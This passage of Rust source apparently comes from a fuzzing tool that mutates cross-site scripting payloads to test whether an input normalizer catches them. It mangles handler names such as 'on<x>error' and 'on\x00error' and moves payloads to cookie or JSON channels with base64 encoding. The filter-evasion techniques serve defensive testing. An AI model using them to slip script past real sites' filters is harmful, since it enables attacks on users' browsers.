/// on one payload cancel each other: the variant runs neither as sent nor as stripped.
/// Excluded at the mutator POINTS, in both orders: X6 does not offer `midtoken-ctrl` on a
/// payload with a control-only separator, X4 does not offer a control separator on a
/// payload whose handler name carries the control marker. The points are what the search,
/// the shrinking and `--replay` (`replay_chain`) all ask, so no path can build the pair.
pub fn strips_controls_conflict(tokens: &[Token]) -> bool {
    control_only_separator(tokens) && has_midtoken_control(tokens)
}

// ── X7 · channel move (reuses S10) ───────────────────────────────────────────────

/// X7 — the same payload moved to another injection channel (plan §2.3; reuses the S10
/// machinery, [`super::move_assumption`]). The token stream is untouched. Backend is
/// [`Backend::None`] unless the value is encoded in a way the normalizer undoes on the
/// origin channel but not on the target ([`super::decodes`]), which is an app-side decode
/// assumption, exactly as for S10.
pub struct HtmlChannelMove;

impl Mutator<Html> for HtmlChannelMove {
    fn id(&self) -> &'static str {
        "x7-channel"
    }
    fn forms(&self) -> Vec<&'static str> {
        channel_targets().iter().map(|(form, _)| *form).collect()
    }
    fn modules(&self) -> &'static [&'static str] {
        &["xss"]
    }
    fn backend(&self) -> Backend {
        Backend::AppDecode(super::Encoding::Base64)
    }
    fn preserves_semantics(&self) -> bool {
        true
    }
    /// Keeps the seed's trigger: the label of the payload's own handler.
    fn interaction(&self, s: &HtmlSubject, _p: &Point) -> Interaction {
        payload_interaction(s)
    }
    fn points(&self, s: &HtmlSubject) -> Vec<Point> {
        if !is_value_channel(&s.channel) {
            return Vec::new();
        }
        let payload = s.payload();
        channel_targets()
            .into_iter()
            .enumerate()
            // Only targets that carry the payload intact: the guard shared with S10
            // (`crate::transport::untransportable`).
            .filter(|(_, (_, target))| {
                *target != s.channel && crate::transport::untransportable(target, &payload).is_none()
            })
            .map(|(at, (form, target))| Point {
                at,
                form,
                backend: super::move_assumption(&payload, &s.channel, &target),
                semantics: Semantics::Exact,
            })
            .collect()
    }
    fn apply(&self, s: &HtmlSubject, p: &Point) -> HtmlSubject {
        let (_, channel) = channel_targets().into_iter().nth(p.at).expect("point from points()");
        Subject { channel, context: s.context, tokens: s.tokens.clone() }
    }
}

// ── X6 · mid-token tag / control (neutralized) ───────────────────────────────────

/// X6 — break a handler name with an injected mid-token tag (`on<x>error`) or a control
/// byte (`on\x00error`). **Neutralized** (plan §1.4): the normalizer's `strip_midtoken_tags`
/// / `strip_midtoken_controls` reconstruct the name in the derived channel, so a bypass
/// here is a normalizer regression, not an expected result (marked like S6/S7).
///
/// Assumption (PR-6b correction of PR-6a, which said `none`): a browser does not run the
/// variant as such — the tokenizer ends the tag at the inserted `<x>`, and replaces a NUL
/// in a name with U+FFFD — so it is the same attack only if the APPLICATION strips the
/// inserted markup / control ([`Backend::AppStripsMarkup`], app-side, out of the gate).
/// "Neutralized" also holds only on the channels whose values go through the normalizer's
/// derived transforms: cookies get none of them and JSON leaves no mid-token strip, so an
/// X6 variant moved there by X7 is a real miss UNDER that assumption (see PR-6b.md).
///
/// Termination: a form is offered only when the marker is not already present in the
/// name, so re-application reaches a fixed point.
pub struct MidToken;

const X6_FORMS: &[(&str, &str)] = &[("midtoken-tag", "<x>"), ("midtoken-ctrl", "\u{0}")];

impl Mutator<Html> for MidToken {
    fn id(&self) -> &'static str {
        "x6-midtoken"
    }
    fn forms(&self) -> Vec<&'static str> {
        X6_FORMS.iter().map(|(form, _)| *form).collect()
    }
    fn modules(&self) -> &'static [&'static str] {
        &["xss"]
    }
    fn backend(&self) -> Backend {
        Backend::AppStripsMarkup
    }
    fn preserves_semantics(&self) -> bool {
        true
    }
    fn status(&self) -> Status {
        Status::Neutralized
    }
    /// Keeps the seed's trigger: the label of the payload's own handler.
    fn interaction(&self, s: &HtmlSubject, _p: &Point) -> Interaction {
        payload_interaction(s)
    }
    fn points(&self, s: &HtmlSubject) -> Vec<Point> {
        let mut out = Vec::new();
        for at in handler_positions(&s.tokens) {
            for &(form, marker) in X6_FORMS {
                // Not the control marker on a payload with a control-only tag separator:
                // see `strips_controls_conflict`.
                if is_control(marker) && control_only_separator(&s.tokens) {
                    continue;
                }
                if !s.tokens[at].text.contains(marker) {
                    out.push(Point { at, form, backend: Backend::AppStripsMarkup, semantics: Semantics::Exact });
                }
            }
        }
        out
    }
    fn apply(&self, s: &HtmlSubject, p: &Point) -> HtmlSubject {
        let marker = X6_FORMS.iter().find(|(f, _)| *f == p.form).expect("known form").1;
        let name = &s.tokens[p.at].text;
        // Insert the marker after the `on` prefix (inside the identifier).
        let split = 2.min(name.len());
        let mangled = format!("{}{}{}", &name[..split], marker, &name[split..]);
        canonical(s, splice(&s.tokens, p.at, p.at + 1, vec![Token::new(Kind::AttrName, mangled)]))
    }
}
